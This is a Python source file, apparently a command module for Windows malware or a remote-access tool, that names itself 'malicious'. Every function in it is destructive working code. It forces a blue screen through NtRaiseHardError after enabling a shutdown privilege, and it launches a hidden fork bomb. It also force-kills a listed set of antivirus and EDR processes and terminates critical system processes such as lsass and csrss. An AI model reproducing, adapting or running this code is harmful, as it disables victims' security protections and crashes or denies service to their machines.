import ctypes, ctypes.wintypes as wt, subprocess

NAME = "malicious"
_HIDE = 0x08000000
_NO_WIN = 0x08000000

_AV_PROCESSES = [
    "MsMpEng.exe", "NisSrv.exe", "MpUdf.exe", "SecurityHealthService.exe", "MsSense.exe",
    "SgrmBroker.exe", "smartscreen.exe", "avastsvc.exe", "avastui.exe", "AvastSvc.exe",
    "avgsvc.exe", "avgui.exe", "avgwdsvc.exe", "ekrn.exe", "egui.exe", "avp.exe",
    "avpui.exe", "kavfs.exe", "bdagent.exe", "vsserv.exe", "mcshield.exe", "mfemms.exe",
    "mfetp.exe", "sophoshealth.exe", "SAVService.exe", "SophosFIMService.exe",
    "CylanceSvc.exe", "SentinelAgent.exe", "CSFalconService.exe",
]


class _LUID(ctypes.Structure):
    _fields_ = [("LowPart", wt.DWORD), ("HighPart", wt.LONG)]


class _LUID_AND_ATTRIBUTES(ctypes.Structure):
    _fields_ = [("Luid", _LUID), ("Attributes", wt.DWORD)]


class _TOKEN_PRIVILEGES(ctypes.Structure):
    _fields_ = [("PrivilegeCount", wt.DWORD), ("Privileges", _LUID_AND_ATTRIBUTES * 1)]


def _enable_priv(name):
    try:
        advapi = ctypes.windll.advapi32
        k32 = ctypes.windll.kernel32
        k32.GetCurrentProcess.restype = wt.HANDLE
        advapi.OpenProcessToken.argtypes = [wt.HANDLE, wt.DWORD, ctypes.POINTER(wt.HANDLE)]
        advapi.OpenProcessToken.restype = wt.BOOL
        token = wt.HANDLE()
        if not advapi.OpenProcessToken(k32.GetCurrentProcess(), 0x28, ctypes.byref(token)):
            return False
        luid = _LUID()
        advapi.LookupPrivilegeValueW.argtypes = [wt.LPCWSTR, wt.LPCWSTR, ctypes.POINTER(_LUID)]
        advapi.LookupPrivilegeValueW.restype = wt.BOOL
        if not advapi.LookupPrivilegeValueW(None, name, ctypes.byref(luid)):
            return False
        tp = _TOKEN_PRIVILEGES()
        tp.PrivilegeCount = 1
        tp.Privileges[0].Luid = luid
        tp.Privileges[0].Attributes = 2
        advapi.AdjustTokenPrivileges.argtypes = [wt.HANDLE, wt.BOOL, ctypes.c_void_p,
                                                 wt.DWORD, ctypes.c_void_p, ctypes.c_void_p]
        advapi.AdjustTokenPrivileges.restype = wt.BOOL
        advapi.AdjustTokenPrivileges(token, False, ctypes.byref(tp), 0, None, None)
        return k32.GetLastError() == 0
    except Exception:
        return False


def bsod(args=None):
    """Raise a hard error with shutdown response -> blue screen."""
    try:
        _enable_priv("SeShutdownPrivilege")
        ntdll = ctypes.windll.ntdll
        fn = ntdll.NtRaiseHardError
        fn.argtypes = [wt.ULONG, wt.ULONG, wt.ULONG, ctypes.c_void_p,
                       wt.ULONG, ctypes.POINTER(wt.ULONG)]
        fn.restype = wt.ULONG
        resp = wt.ULONG(0)
        fn(0xC0000022, 0, 0, None, 6, ctypes.byref(resp))
        return "[+] BSOD triggered"
    except Exception as e:
        return f"[!] {e}"


def forkbomb(args=None):
    """Spawn busy workers to exhaust CPU and memory."""
    try:
        n = 48
        for _ in range(n):
            subprocess.Popen(
                ["cmd.exe", "/c", "for /L %i in (1,1,100000000) do @ver >nul"],
                creationflags=_NO_WIN, stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL, stdin=subprocess.DEVNULL,
            )
        return f"[+] fork bomb started ({n} workers)"
    except Exception as e:
        return f"[!] {e}"


def killav(args=None):
    killed = []
    for name in _AV_PROCESSES:
        try:
            r = subprocess.run(["taskkill", "/F", "/T", "/IM", name],
                               capture_output=True, creationflags=_HIDE, timeout=10)
            if r.returncode == 0:
                killed.append(name)
        except Exception:
            pass
    if killed:
        return "[+] killed: " + ", ".join(killed)
    return "[~] no security processes found to kill"


def critkill(args=None):
    killed = []
    for name in ("csrss.exe", "wininit.exe", "lsass.exe", "services.exe", "smss.exe"):
        try:
            r = subprocess.run(["taskkill", "/F", "/T", "/IM", name],
                               capture_output=True, creationflags=_HIDE, timeout=10)
            if r.returncode == 0:
                killed.append(name)
        except Exception:
            pass
    if killed:
        return "[+] terminated: " + ", ".join(killed)
    return "[!] failed to terminate critical processes (need admin)"


COMMANDS = {"bsod": bsod, "forkbomb": forkbomb, "killav": killav, "critkill": critkill}
